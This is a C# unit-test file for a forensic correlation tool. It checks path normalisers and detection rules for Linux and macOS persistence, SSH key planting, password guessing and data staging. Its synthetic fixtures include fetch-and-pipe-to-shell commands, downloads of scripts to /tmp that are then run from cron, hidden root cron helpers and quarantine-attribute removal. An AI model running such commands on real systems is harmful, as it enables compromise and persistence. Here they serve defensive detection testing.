using System.Text.Json;
using ForenSight.Core;
using ForenSight.Modules.Analyzers;
using ForenSight.Modules.Common;
using Xunit;
using static ForenSight.Tests.Functional.CorrelationKit;

namespace ForenSight.Tests.Functional;

/// <summary>P5 / W2: the 30 macOS and Linux projections, the POSIX normalisers, and the 14 W2 playbooks (positive, negative and guard per rule; synthetic facts only).</summary>
public sealed class CorrelationP5W2Tests
{
    private const string Raj = Dom + "-1001", Bob = Dom + "-1002";
    private static string Z(DateTime t) => t.ToString("yyyy-MM-ddTHH:mm:ssZ");
    private static readonly DateTime T0 = new(2026, 10, 2, 9, 0, 0, DateTimeKind.Utc);
    private static string T(int min) => Z(T0.AddMinutes(min));
    private static string L(int min) => T0.AddMinutes(min).ToString("yyyy-MM-ddTHH:mm:ss.fffffffzzz");

    private static Fact Lx(string sub, params (string K, string V)[] f) => Mod("linux.artifacts", sub, f);
    private static Fact Mc(string sub, params (string K, string V)[] f) => Mod("macos.artifacts", sub, f);
    private static Fact One(IEnumerable<Fact> facts, string rule) => Assert.Single(Findings(Run(facts), rule));
    private static void None(IEnumerable<Fact> facts, string rule) => Assert.Empty(Findings(Run(facts), rule));
    private static string[] Links(Fact f) => Steps(f).Skip(1).Select(s => s.GetProperty("link_type").GetString()!).ToArray();

    // ---- facts ------------------------------------------------------------------------------------------------

    private static Fact Sudo(int min, string user = "raj", string cmd = "/usr/bin/apt update", string to = "root", string uid = "1000") =>
        Lx("Auth / Logons (journald)", ("event_type", "sudo"), ("user", user), ("detail", cmd), ("elevated_to", to), ("process", "sudo"), ("uid", uid), ("timestamp_utc", L(min)), ("raw_line", $"{user} : TTY=/dev/pts/0 ; USER={to} ; COMMAND={cmd}"));
    private static Fact SshIn(int min, string user = "raj", string from = "198.51.100.7:50001", string? fp = null) =>
        Lx("Auth / Logons (journald)", fp is null
            ? new[] { ("event_type", "login_success"), ("user", user), ("remote", from), ("detail", "publickey"), ("process", "sshd-session"), ("timestamp_utc", L(min)) }
            : new[] { ("event_type", "login_success"), ("user", user), ("remote", from), ("detail", "publickey"), ("process", "sshd-session"), ("timestamp_utc", L(min)), ("fingerprint_sha256", fp) });
    private static Fact SshFail(int sec, string user = "raj", string from = "198.51.100.7:50001") =>
        Lx("Auth / Logons (journald)", ("event_type", "login_failure"), ("user", user), ("remote", from), ("detail", "invalid_user"), ("process", "sshd-session"), ("timestamp_utc", T0.AddSeconds(sec).ToString("yyyy-MM-ddTHH:mm:ss.fffffffzzz")));
    private static Fact Xdg(string exec, string user = "raj") =>
        Lx("Persistence (XDG autostart)", ("name", "Updater"), ("exec", exec), ("autostart_enabled", "true"), ("source_file", $"/home/{user}/.config/autostart/u.desktop"));
    private static Fact Cron(string entry, string owner = "raj", string userField = "False") =>
        Lx("Persistence (cron)", ("source_kind", "user_crontab"), ("owner", owner), ("has_embedded_user_field", userField), ("entry", entry), ("source_file", $"/var/spool/cron/crontabs/{owner}"));
    private static Fact Hist(string cmd, string user = "raj", int? min = null) =>
        min is null ? Lx("Shell Command History", ("shell", "bash"), ("sequence", "1"), ("command", cmd), ("source_file", $"/home/{user}/.bash_history"))
                    : Lx("Shell Command History", ("shell", "bash"), ("sequence", "1"), ("command", cmd), ("timestamp_utc", L(min.Value)), ("source_file", $"/home/{user}/.bash_history"));
    private static Fact Flag(string path, Severity sev = Severity.High) => Finding("analyzers.keywordhash", "Hash Match", sev, ("path", path), ("matchedValue", "ab12"));
    private static Fact Torrent(string save, string up = "9646899200") => Mod("crossplatform.filecategory", "P2P Apps", ("record_type", "torrent activity"), ("save_path", save), ("torrent_name", "x.iso"), ("bytes_uploaded", up));
    private static Fact CloudRoot(string root) => Mod("crossplatform.filecategory", "Cloud-Sync", ("record_type", "installed item"), ("app", "Dropbox"), ("path", root));
    private static Fact Fp(string sub, string path, params (string K, string V)[] more) => Mod("crossplatform.filecategory", sub, new[] { ("path", path) }.Concat(more).ToArray());
    private const string FpA = "SHA256:JkZsq3Xn0Ry4mUP6T3x9yFh2uVbEoQKLw1aCdNzS8gE", FpB = "SHA256:Zk1sq3Xn0Ry4mUP6T3x9yFh2uVbEoQKLw1aCdNzS8gE";

    // ---- normalisers ------------------------------------------------------------------------------------------

    [Theory]
    [InlineData("/private/tmp/x", "/tmp/x")]
    [InlineData("/private/var/folders/ab/x", "/var/folders/ab/x")]
    [InlineData("/Private/Etc/hosts", "/etc/hosts")]
    [InlineData("/private/other/x", "/private/other/x")]
    public void MacAlias_folds_the_macos_private_aliases(string raw, string key) => Assert.Equal(key, JoinKeys.MacAlias(JoinKeys.PathKey(raw)));

    [Fact]
    public void A_private_tmp_download_joins_a_tmp_run() => Assert.Equal(JoinKeys.PathKey("/tmp/x"), JoinKeys.MacAlias(JoinKeys.PathKey("/private/tmp/x")));

    [Theory]
    [InlineData("file:///home/raj/menu%20a.png", "/home/raj/menu a.png")]
    [InlineData("file://localhost/home/raj/a.txt", "/home/raj/a.txt")]
    [InlineData("trash:///a.txt", null)]
    [InlineData("/home/raj/a.txt", null)]
    public void FileUrlPath_strips_the_scheme_and_decodes(string raw, string? key) => Assert.Equal(key, JoinKeys.FileUrlPath(raw));

    [Theory]
    [InlineData("*/17 * * * * root /tmp/.systemd-helper 3", true, "/tmp/.systemd-helper")]
    [InlineData("*/23 * * * * /usr/bin/env true", false, "/usr/bin/env")]
    [InlineData("@reboot root /usr/bin/env true", true, "/usr/bin/env")]
    [InlineData("*/5 * * * * bash /tmp/run.sh", false, "/tmp/run.sh")]
    [InlineData("SHELL=/bin/sh", true, null)]
    [InlineData("17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly", true, null)]
    public void CronCommand_drops_the_schedule_and_user(string entry, bool user, string? key) => Assert.Equal(key, JoinKeys.CronCommand(entry, user));

    [Theory]
    [InlineData("chmod +x /tmp/p.sh", "/tmp/p.sh")]
    [InlineData("sudo bash /tmp/p.sh --now", "/tmp/p.sh")]
    [InlineData("/tmp/p.sh arg", "/tmp/p.sh")]
    [InlineData("FOO=1 /tmp/p.sh", "/tmp/p.sh")]
    [InlineData("ls -la /home", null)]
    [InlineData("./p.sh", null)]
    [InlineData("chmod +x p.sh", null)]
    [InlineData("curl -s http://x/y | bash", null)]
    public void ShellPath_names_the_program_or_the_first_absolute_argument(string cmd, string? key) => Assert.Equal(key, JoinKeys.ShellPath(cmd));

    [Theory]
    [InlineData("xattr -dr com.apple.quarantine /Users/raj/Downloads/Foo.app", "foo")]
    [InlineData("sudo xattr -d com.apple.quarantine ~/Downloads/Bar.dmg", "bar")]
    [InlineData("xattr -l /Users/raj/Downloads/Foo.app", null)]
    [InlineData("xattr -p com.apple.quarantine /Users/raj/Downloads/Foo.app", null)]
    [InlineData("echo com.apple.quarantine", null)]
    public void QuarantineTarget_needs_a_delete_flag_and_names_the_app(string cmd, string? key) => Assert.Equal(key, JoinKeys.QuarantineTarget(cmd));

    [Theory]
    [InlineData("wget -O /tmp/p.sh http://x/p.sh", "/tmp/p.sh")]
    [InlineData("wget -qO /tmp/p.sh http://x/p.sh", "/tmp/p.sh")]
    [InlineData("wget --output-document=/tmp/p.sh http://x/p.sh", "/tmp/p.sh")]
    [InlineData("wget -O/tmp/p.sh http://x/p.sh", "/tmp/p.sh")]
    [InlineData("curl -s http://x/p.sh > /tmp/p.sh", "/tmp/p.sh")]
    [InlineData("curl -s http://x/p.sh >/tmp/p.sh", "/tmp/p.sh")]
    [InlineData("wget -qO- http://x/p.sh | bash", null)]
    [InlineData("wget http://x/tool.tar.gz", null)]
    [InlineData("wget -O p.sh http://x/p.sh", null)]
    [InlineData("echo hi > /tmp/p.sh", null)]
    [InlineData("curl -o /tmp/a http://x/a", "/tmp/a")]
    public void CommandTarget_follows_wget_output_and_a_redirect(string cmd, string? key) => Assert.Equal(key, JoinKeys.CommandTarget(cmd));

    [Theory]
    [InlineData(FpA, FpA)]
    [InlineData("MD5:aa:bb", null)]
    [InlineData("SHA256:short", null)]
    public void Fingerprint_is_the_sha256_form_only(string raw, string? key) => Assert.Equal(key, JoinKeys.Fingerprint(raw));

    // ---- coverage ---------------------------------------------------------------------------------------------

    [Fact]
    public void Deferred_is_empty_and_every_w2_source_is_projected_or_not_an_act()
    {
        Assert.Empty(CorrelationTable.Deferred);
        var projected = new[]
        {
            "App Usage", "Audit Log (auditd)", "Auth / Logons (wtmpdb/lastlog2)", "Auth / Logons (journald)", "Auth / Logons (wtmp/btmp/utmp)", "Auth/Sudo Log", "Last Login (lastlog)",
            "Persistence (rc.local)", "Persistence (XDG autostart)", "Persistence (cron)", "Persistence (systemd units)", "Persistence (On-Disk Catalog)", "Privacy Grants (TCC)",
            "Recent Items (MRU)", "Recent Files (XBEL)", "SSH Keys/Trust", "Shell Command History", "Download Provenance (Quarantine)", "Downloads Without Source URL",
            "Unified Logs", "Unified Logs (Lab)", "System Journal (journald)", "Docker Container", "Podman Container", "File Hash",
        };
        foreach (var s in projected) Assert.Equal(CorrelationTable.Coverage.Projected, CorrelationTable.StatusOf(s));
        foreach (var s in new[] { "Package History (dpkg/apt)", "Package History (dnf/yum)", "Package History RPMDB", "System Log (syslog/messages)", "Docker Registry Credentials" })
            Assert.Equal(CorrelationTable.Coverage.NotAnAct, CorrelationTable.StatusOf(s));
        Assert.True(CorrelationTable.Projections.ContainsKey(("linux.containers.lab", "File Hash")));
    }

    [Fact]
    public void Coverage_fact_reports_no_deferred_sources()
    {
        var cov = Coverage(Run(new[] { Sudo(0) }));
        Assert.Equal("0", cov.Fields["subartifacts_deferred_w2"]);
        Assert.Equal("0", cov.Fields["deferred_w2_facts_seen"]);
        Assert.Equal("", cov.Fields["unknown_subartifacts"]);
    }

    [Fact]
    public void A_sudo_row_run_by_the_root_writer_still_projects_its_human_actor()
    {
        var all = Run(new[] { Sudo(0, uid: "0"), Sudo(1, uid: "0", cmd: "/usr/bin/id") });
        var act = Activity(all);
        Assert.Contains(act, a => a.Fields["account"] == "raj");
        Assert.DoesNotContain(act, a => a.Fields["account"] is "root" or "Unattributed");
    }

    // ---- COR-ROOTCRON-01 --------------------------------------------------------------------------------------

    [Fact]
    public void Rootcron_a_temp_folder_startup_entry_and_a_jump_to_root_by_one_account()
    {
        var f = One(new[] { Xdg("/tmp/.systemd-helper 86400"), Sudo(5) }, "COR-ROOTCRON-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "sidebyside" }, Links(f));
        Assert.Contains("raj", f.Fields["accounts"]);
        Assert.Contains("Updater", f.Fields["title"]);
        One(new[] { Cron("*/17 * * * * /dev/shm/.h 3"), Sudo(5) }, "COR-ROOTCRON-01");
    }

    [Fact]
    public void Rootcron_a_benign_root_cron_another_account_or_a_non_root_sudo_is_no_finding()
    {
        None(new[] { Cron("*/23 * * * * /usr/bin/env true"), Sudo(5) }, "COR-ROOTCRON-01");   // the program is not in a temporary folder
        None(new[] { Xdg("/tmp/.h"), Sudo(5, user: "other") }, "COR-ROOTCRON-01");   // another account never links
        None(new[] { Xdg("/tmp/.h"), Sudo(5, to: "postgres") }, "COR-ROOTCRON-01");   // not a jump to root
        None(new[] { CronD("*/30 * * * * root /usr/bin/something 1"), Sudo(5) }, "COR-ROOTCRON-01");   // a root entry that runs a system program
        None(new[] { CronD("*/30 * * * * www-data /tmp/.p5-sync/updater 1"), Sudo(5) }, "COR-ROOTCRON-01");   // runs as another account than the jump target
    }

    private static Fact CronD(string entry) => Lx("Persistence (cron)", ("source_kind", "cron_d"), ("owner", ""), ("has_embedded_user_field", "True"), ("entry", entry), ("source_file", "/etc/cron.d/p5-sync"));

    [Fact]
    public void Rootcron_a_root_cron_d_line_in_a_temp_folder_links_to_the_jump_to_root_by_the_account_it_runs_as()
    {
        var f = One(new[] { CronD("*/30 * * * * root /tmp/.p5-sync/updater 1"), Sudo(5) }, "COR-ROOTCRON-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "value" }, Links(f));
        Assert.Contains("updater", f.Fields["title"]);
        Assert.Equal("User", Steps(f)[1].GetProperty("join_key").GetString());
        One(new[] { Lx("Persistence (cron)", ("source_kind", "user_crontab"), ("owner", "root"), ("has_embedded_user_field", "False"), ("entry", "@reboot /dev/shm/x"), ("source_file", "/var/spool/cron/crontabs/root")), Sudo(5) }, "COR-ROOTCRON-01");
        One(new[] { Lx("Persistence (systemd units)", ("scope", "system"), ("unit_name", "u.service"), ("exec_start", "/tmp/x"), ("source_file", "/etc/systemd/system/u.service")), Sudo(5) }, "COR-ROOTCRON-01");
        var su = Lx("Auth / Logons (journald)", ("event_type", "session_opened"), ("user", "root"), ("process", "su"), ("timestamp_utc", L(5)), ("raw_line", "pam_unix(su-l:session): session opened for user root(uid=0) by raj(uid=1000)"));
        One(new[] { CronD("*/30 * * * * root /tmp/.p5-sync/updater 1"), su }, "COR-ROOTCRON-01");
    }

    [Fact]
    public void Rootcron_a_sudo_row_with_no_target_field_runs_as_root_by_its_command_line()
    {
        var plain = Lx("Auth / Logons (journald)", ("event_type", "sudo"), ("user", "raj"), ("detail", "/usr/bin/id"), ("timestamp_utc", L(5)), ("raw_line", "raj : TTY=/dev/pts/0 ; USER=root ; COMMAND=/usr/bin/id"));
        One(new[] { Xdg("/tmp/.h"), plain }, "COR-ROOTCRON-01");
    }

    // ---- COR-SHELLDLRUN-01 ------------------------------------------------------------------------------------

    [Fact]
    public void Shelldlrun_download_chmod_and_a_startup_entry_naming_the_file_are_one_finding()
    {
        var facts = new[] { Hist("curl -o /tmp/p.sh http://203.0.113.9/p.sh"), Hist("chmod +x /tmp/p.sh"), Cron("*/5 * * * * /tmp/p.sh") };
        var f = One(facts, "COR-SHELLDLRUN-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "record", "record" }, Links(f));
        Assert.Contains("p.sh", f.Fields["title"]);
        Assert.Equal("3 of 3 steps (1 optional)", f.Fields["completeness"]);
    }

    [Fact]
    public void Shelldlrun_wget_and_a_redirect_and_the_bare_run_also_link()
    {
        One(new[] { Hist("wget -O /home/raj/bin/t http://203.0.113.9/t"), Hist("/home/raj/bin/t") }, "COR-SHELLDLRUN-01");
        One(new[] { Hist("curl -s http://203.0.113.9/t > /tmp/t"), Hist("sudo /tmp/t") }, "COR-SHELLDLRUN-01");
    }

    [Fact]
    public void Shelldlrun_needs_the_file_to_be_run_and_ignores_pipes_relative_names_and_system_folders()
    {
        None(new[] { Hist("curl -o /tmp/p.sh http://203.0.113.9/p.sh") }, "COR-SHELLDLRUN-01");   // never made executable or run
        None(new[] { Hist("curl -s http://203.0.113.9/p.sh | sh") }, "COR-SHELLDLRUN-01");   // no file on disk to link
        None(new[] { Hist("curl -o p.sh http://203.0.113.9/p.sh"), Hist("chmod +x p.sh") }, "COR-SHELLDLRUN-01");   // relative name
        None(new[] { Hist("curl -o /usr/lib/x http://203.0.113.9/x"), Hist("/usr/lib/x") }, "COR-SHELLDLRUN-01");   // not a user or temporary folder
        None(new[] { Hist("curl -o /tmp/p.sh http://203.0.113.9/p.sh"), Hist("chmod +x /tmp/other.sh") }, "COR-SHELLDLRUN-01");   // a different file
    }

    [Fact]
    public void Shelldlrun_a_macos_private_tmp_download_joins_a_tmp_run()
    {
        One(new[] { Hist("curl -o /private/tmp/p.sh http://203.0.113.9/p.sh"), Hist("/tmp/p.sh"), Mc("App Usage", ("app", "Foo"), ("start_utc", L(0))) }, "COR-SHELLDLRUN-01");
    }

    // ---- COR-SSHKEY-01 ----------------------------------------------------------------------------------------

    private static Fact AuthKey(string fp, string user = "raj", int? min = -5) =>
        Lx("SSH Keys/Trust", min is null
            ? new[] { ("artifact", "authorized_keys"), ("key_type", "ssh-ed25519"), ("fingerprint_sha256", fp), ("comment", "me@host"), ("source_file", $"/home/{user}/.ssh/authorized_keys") }
            : new[] { ("artifact", "authorized_keys"), ("key_type", "ssh-ed25519"), ("fingerprint_sha256", fp), ("comment", "me@host"), ("source_file", $"/home/{user}/.ssh/authorized_keys"), ("file_modified_utc", L(min.Value)) });

    [Fact]
    public void Sshkey_a_listed_key_and_a_sign_in_with_the_same_fingerprint_is_a_high_identity_link()
    {
        var f = One(new[] { AuthKey(FpA), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");
        Assert.Equal(Severity.High, f.Severity);
        Assert.Equal(new[] { "identity" }, Links(f));
        Assert.Equal("Fingerprint", Steps(f)[1].GetProperty("join_key").GetString());
    }

    [Fact]
    public void Sshkey_a_long_standing_key_a_key_with_no_file_time_or_a_sign_in_before_the_change_is_no_finding()
    {
        None(new[] { AuthKey(FpA, min: -60 * 24 * 45), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");   // an old entry, a recent sign-in
        None(new[] { AuthKey(FpA, min: null), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");
        None(new[] { AuthKey(FpA, min: 30), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");   // the sign-in came first
        One(new[] { AuthKey(FpA, min: -60 * 24 * 29), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");
    }

    [Fact]
    public void Sshkey_another_fingerprint_a_known_hosts_row_or_a_password_login_is_no_finding()
    {
        None(new[] { AuthKey(FpA), SshIn(10, fp: FpB) }, "COR-SSHKEY-01");
        None(new[] { Lx("SSH Keys/Trust", ("artifact", "known_hosts"), ("fingerprint_sha256", FpA), ("source_file", "/home/raj/.ssh/known_hosts")), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");
        None(new[] { AuthKey(FpA), SshIn(10) }, "COR-SSHKEY-01");   // no fingerprint on the sign-in
    }

    [Fact]
    public void Sshkey_a_macos_unified_log_sign_in_links_the_same_way()
    {
        var login = Mc("Unified Logs", ("event", "SSH Login"), ("event_time", L(10)), ("user_account", "raj"), ("remote_address", "198.51.100.7"), ("fingerprint_sha256", FpA));
        One(new[] { AuthKey(FpA), login }, "COR-SSHKEY-01");
    }

    [Fact]
    public void The_auth_collector_adds_the_fingerprint_of_an_accepted_publickey_line_only()
    {
        var fields = new Dictionary<string, string?>();
        ForenSight.Modules.Linux.LinuxAuthCollector.AddKeyFingerprint(fields, "login_success", $"Accepted publickey for raj from 198.51.100.7 port 50001 ssh2: ED25519 {FpA}");
        Assert.Equal(FpA, fields["fingerprint_sha256"]);
        var none = new Dictionary<string, string?>();
        ForenSight.Modules.Linux.LinuxAuthCollector.AddKeyFingerprint(none, "login_success", "Accepted password for raj from 198.51.100.7 port 50001 ssh2");
        ForenSight.Modules.Linux.LinuxAuthCollector.AddKeyFingerprint(none, "login_failure", $"Failed publickey for raj ssh2: ED25519 {FpA}");
        Assert.Empty(none);
    }

    [Fact]
    public void The_text_auth_parser_and_the_mac_unified_log_parser_both_carry_the_accepted_key_fingerprint()
    {
        var lin = ForenSight.Modules.Linux.LinuxAuthCollector.ParseAuthLogLines("linux.artifacts",
            new[] { $"Oct  2 09:00:00 host sshd[1]: Accepted publickey for raj from 198.51.100.7 port 50001 ssh2: ED25519 {FpA}", "Oct  2 09:00:01 host sshd[2]: Accepted password for raj from 198.51.100.7 port 50002 ssh2" },
            "/var/log/auth.log", "debian");
        Assert.Equal(FpA, lin[0].Fields["fingerprint_sha256"]);
        Assert.False(lin[1].Fields.ContainsKey("fingerprint_sha256"));
        string Row(string msg) => System.Text.Json.JsonSerializer.Serialize(new Dictionary<string, object>
        {
            ["timestamp"] = "2026-01-02 04:00:00.000001+0530", ["eventMessage"] = msg, ["processImagePath"] = "/usr/sbin/sshd-session", ["processID"] = 42,
            ["subsystem"] = "", ["category"] = "", ["messageType"] = "Default", ["userID"] = 0,
        });
        var mac = ForenSight.Modules.MacOS.MacUnifiedLogCollector.Parse("m", Row($"Accepted publickey for bob from 192.0.2.7 port 51000 ssh2: RSA {FpA}") + "\n" + Row("Accepted password for bob from 192.0.2.7 port 51001 ssh2"),
            new Dictionary<string, string>(), new Dictionary<int, string>(), out _);
        Assert.Equal(FpA, mac.Single(f => f.Fields["auth_method"] == "publickey").Fields["fingerprint_sha256"]);
        Assert.DoesNotContain(mac, f => f.Fields["auth_method"] == "password" && f.Fields.ContainsKey("fingerprint_sha256"));
    }

    [Fact]
    public void Sshkey_a_key_that_signed_in_before_the_file_changed_was_there_first_and_is_no_finding()
    {
        None(new[] { AuthKey(FpA, min: -5), SshIn(-60, fp: FpA), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");
        One(new[] { AuthKey(FpA, min: -5), SshIn(-60, fp: FpB), SshIn(10, fp: FpA) }, "COR-SSHKEY-01");   // an earlier sign-in with another key does not count
    }

    // ---- COR-PWGUESS-01 (Linux arm) ---------------------------------------------------------------------------

    [Fact]
    public void Pwguess_failed_ssh_sign_ins_then_a_success_for_the_same_user_and_address()
    {
        var facts = Enumerable.Range(0, 6).Select(i => SshFail(i * 20)).Append(SshIn(5)).ToList();
        var f = One(facts, "COR-PWGUESS-01");
        Assert.Equal(Severity.Medium, f.Severity);
    }

    [Fact]
    public void Pwguess_a_burst_with_no_success_or_a_different_address_is_no_finding()
    {
        None(Enumerable.Range(0, 6).Select(i => SshFail(i * 20, user: "nosuchuser1")), "COR-PWGUESS-01");
        None(Enumerable.Range(0, 6).Select(i => SshFail(i * 20)).Append(SshIn(5, from: "203.0.113.9:1")), "COR-PWGUESS-01");
    }

    [Fact]
    public void Pwguess_a_burst_and_a_success_from_this_host_still_fire()
    {
        var facts = Enumerable.Range(0, 12).Select(i => SshFail(i * 5, user: "p5guess", from: $"127.0.0.1:{48560 + i}")).Append(SshIn(2, user: "p5guess", from: "127.0.0.1:35408")).ToList();
        One(facts, "COR-PWGUESS-01");
        None(Enumerable.Range(0, 12).Select(i => SshFail(i * 5, user: "p5guess", from: "127.0.0.1:1")).Append(SshIn(2, user: "p5guess", from: "203.0.113.9:1")), "COR-PWGUESS-01");   // a different source
        None(Enumerable.Range(0, 12).Select(i => SshFail(i * 5, user: "p5guess", from: "127.0.0.1:1")).Append(SshIn(2, user: "other", from: "127.0.0.1:2")), "COR-PWGUESS-01");   // a different user
    }

    [Fact]
    public void P2pshare_only_the_torrents_own_file_or_folder_links_not_other_files_beside_it()
    {
        Fact Named(string name) => Mod("crossplatform.filecategory", "P2P Apps", ("record_type", "torrent activity"), ("save_path", "/home/raj/dl"), ("torrent_name", name), ("bytes_uploaded", "100"));
        One(new[] { Named("pack"), Flag("/home/raj/dl/pack/a.rar") }, "COR-P2PSHARE-01");
        One(new[] { Named("case.rar"), Flag("/home/raj/dl/case.rar") }, "COR-P2PSHARE-01");
        None(new[] { Named("pack"), Flag("/home/raj/dl/other.rar") }, "COR-P2PSHARE-01");
        None(new[] { Named("pack"), Flag("/home/raj/dl/pack2/a.rar") }, "COR-P2PSHARE-01");
        None(new[] { Named(".."), Flag("/home/raj/a.rar") }, "COR-P2PSHARE-01");
    }

    // ---- COR-P2PSHARE-01 / COR-CLOUDHIT-01 / COR-ARCHIVESTAGE-01 ------------------------------------------------

    [Fact]
    public void P2pshare_a_flagged_file_inside_a_torrent_save_folder_takes_the_severity_of_the_hit()
    {
        var f = One(new[] { Torrent("/home/raj/Downloads/torrents"), Flag("/home/raj/Downloads/torrents/x.iso") }, "COR-P2PSHARE-01");
        Assert.Equal(Severity.High, f.Severity);
        Assert.Equal(new[] { "record" }, Links(f));
        Assert.Equal("Folder", Steps(f)[1].GetProperty("join_key").GetString());
        Assert.Equal("/home/raj/downloads/torrents/x.iso", Steps(f)[1].GetProperty("join_value").GetString());
        Assert.Equal(Severity.Medium, One(new[] { Torrent("/home/raj/Downloads/torrents"), Flag("/home/raj/Downloads/torrents/x.iso", Severity.Medium) }, "COR-P2PSHARE-01").Severity);
    }

    [Fact]
    public void P2pshare_a_folder_the_client_never_uploaded_from_is_no_finding()
    {
        None(new[] { Torrent("/home/raj/Downloads/torrents", up: "0"), Flag("/home/raj/Downloads/torrents/x.iso") }, "COR-P2PSHARE-01");
        None(new[] { Mod("crossplatform.filecategory", "P2P Apps", ("record_type", "torrent activity"), ("save_path", "/home/raj/Downloads/torrents")), Flag("/home/raj/Downloads/torrents/x.iso") }, "COR-P2PSHARE-01");   // no upload count recorded
    }

    [Fact]
    public void P2pshare_a_file_elsewhere_an_installed_client_a_sibling_folder_or_a_pii_hit_is_no_finding()
    {
        None(new[] { Torrent("/home/raj/Downloads/torrents"), Flag("/home/raj/Documents/case.rar") }, "COR-P2PSHARE-01");
        None(new[] { Torrent("/home/raj/Downloads/torrents"), Flag("/home/raj/Downloads/torrents2/case.rar") }, "COR-P2PSHARE-01");   // a prefix of the text is not a folder
        None(new[] { Mod("crossplatform.filecategory", "P2P Apps", ("record_type", "installed item"), ("app", "Transmission"), ("path", "/home/raj/.config/transmission")), Flag("/home/raj/.config/transmission/a") }, "COR-P2PSHARE-01");
        None(new[] { Torrent("/home/raj/Downloads/torrents"), Finding("analyzers.keywordhash", "PII Hit", Severity.Medium, ("path", "/home/raj/Downloads/torrents/a.txt"), ("matchedValue", "x")) }, "COR-P2PSHARE-01");
        None(new[] { Torrent("/home"), Flag("/home/raj/a.rar") }, "COR-P2PSHARE-01");   // a folder one level deep swallows too much
    }

    [Fact]
    public void Cloudhit_a_flagged_file_under_a_sync_root_and_not_outside_it()
    {
        var f = One(new[] { CloudRoot("/home/raj/Dropbox"), Flag("/home/raj/Dropbox/plans/a.txt") }, "COR-CLOUDHIT-01");
        Assert.Equal(Severity.High, f.Severity);
        None(new[] { CloudRoot("/home/raj/Dropbox"), Flag("/home/raj/Documents/a.txt") }, "COR-CLOUDHIT-01");
        None(new[] { Mod("crossplatform.filecategory", "Cloud-Sync", ("record_type", "cloud account"), ("local_path", "/home/raj/Dropbox")), Finding("analyzers.keywordhash", "PII Hit", Severity.Medium, ("path", "/home/raj/Dropbox/a.txt"), ("matchedValue", "x")) }, "COR-CLOUDHIT-01");
    }

    [Fact]
    public void Cloudhit_reads_the_root_from_a_census_or_account_row_too()
    {
        One(new[] { Mod("crossplatform.filecategory", "Cloud-Sync", ("record_type", "cloud-only file census"), ("cloud_root", "/Users/raj/Library/CloudStorage/iCloudDrive-x")), Flag("/Users/raj/Library/CloudStorage/iCloudDrive-x/a.txt") }, "COR-CLOUDHIT-01");
        One(new[] { Mod("crossplatform.filecategory", "Cloud-Sync", ("record_type", "cloud account"), ("local_path", "/Users/raj/Dropbox")), Flag("/Users/raj/Dropbox/a.txt") }, "COR-CLOUDHIT-01");
    }

    [Fact]
    public void Archivestage_an_archive_inside_a_sync_folder_and_not_one_left_in_downloads()
    {
        var f = One(new[] { CloudRoot("/home/raj/Dropbox"), Fp("Archive Contents", "/home/raj/Dropbox/pack.zip", ("entries", "3")) }, "COR-ARCHIVESTAGE-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "record" }, Links(f));
        One(new[] { CloudRoot("/home/raj/Dropbox"), Fp("Archive Encryption", "/home/raj/Dropbox/pack.7z") }, "COR-ARCHIVESTAGE-01");
        None(new[] { CloudRoot("/home/raj/Dropbox"), Fp("Archive Contents", "/home/raj/Downloads/pack.zip") }, "COR-ARCHIVESTAGE-01");
    }

    // ---- COR-BROWSERWIPE-01 -----------------------------------------------------------------------------------

    private static Fact Missing(string profile, string browser = "Chrome", string host = "a.test") => Mod("crossplatform.browser", "Sites Missing From History", ("browser", browser), ("profile", profile), ("host", host), ("url", "https://" + host + "/"));
    private static Fact Recovered(string profile, string browser = "Chrome") => Mod("crossplatform.browser", "Deleted History (Recovered)", ("browser", browser), ("profile", profile), ("url", "https://b.test/"), ("visit_time_utc", T(-30)));

    [Fact]
    public void Browserwipe_missing_sites_and_recovered_history_in_one_profile_are_one_finding()
    {
        var f = One(new[] { Missing("Default"), Missing("Default", host: "c.test"), Recovered("Default") }, "COR-BROWSERWIPE-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "value" }, Links(f));
    }

    [Fact]
    public void Browserwipe_one_record_only_another_profile_or_another_browser_is_no_finding()
    {
        None(new[] { Missing("Default") }, "COR-BROWSERWIPE-01");
        None(new[] { Recovered("Default") }, "COR-BROWSERWIPE-01");
        None(new[] { Missing("Default"), Recovered("Profile 1") }, "COR-BROWSERWIPE-01");
        None(new[] { Missing("Default", "Chrome"), Recovered("Default", "Firefox") }, "COR-BROWSERWIPE-01");
    }

    // ---- COR-HIDDENVM-01 --------------------------------------------------------------------------------------

    private static Fact VmInv(string config) => Mod("crossplatform.filecategory", "Virtual Machine Apps", ("record_type", "vm inventory"), ("hypervisor", "VirtualBox"), ("vm_name", "vm1"), ("config_path", config));

    [Fact]
    public void Hiddenvm_a_registered_machine_and_a_disk_in_its_folder()
    {
        var f = One(new[] { VmInv("/home/raj/VirtualBox VMs/vm1/vm1.vbox"), Fp("Virtual Machine Disk Files", "/home/raj/VirtualBox VMs/vm1/vm1.vdi") }, "COR-HIDDENVM-01");
        Assert.Equal(Severity.Medium, f.Severity);
        Assert.Equal(new[] { "record" }, Links(f));
    }

    [Fact]
    public void Hiddenvm_a_disk_in_another_folder_or_an_installed_hypervisor_alone_is_no_finding()
    {
        None(new[] { VmInv("/home/raj/VirtualBox VMs/vm1/vm1.vbox"), Fp("Virtual Machine Disk Files", "/home/raj/VirtualBox VMs/vm2/vm2.vdi") }, "COR-HIDDENVM-01");
        None(new[] { Mod("crossplatform.filecategory", "Virtual Machine Apps", ("record_type", "installed item"), ("app", "VirtualBox"), ("path", "/home/raj/.config/VirtualBox")), Fp("Virtual Machine Disk Files", "/home/raj/.config/VirtualBox/x.vdi") }, "COR-HIDDENVM-01");
    }

    // ---- COR-GATEKEEPER-01 ------------------------------------------------------------------------------------

    private static Fact Quarantine(string name) => Mc("Download Provenance (Quarantine)", ("quarantined_utc", L(-30)), ("file_name", name), ("responsible_app_name", "Safari"), ("downloaded_from_url", "https://example.test/x"));
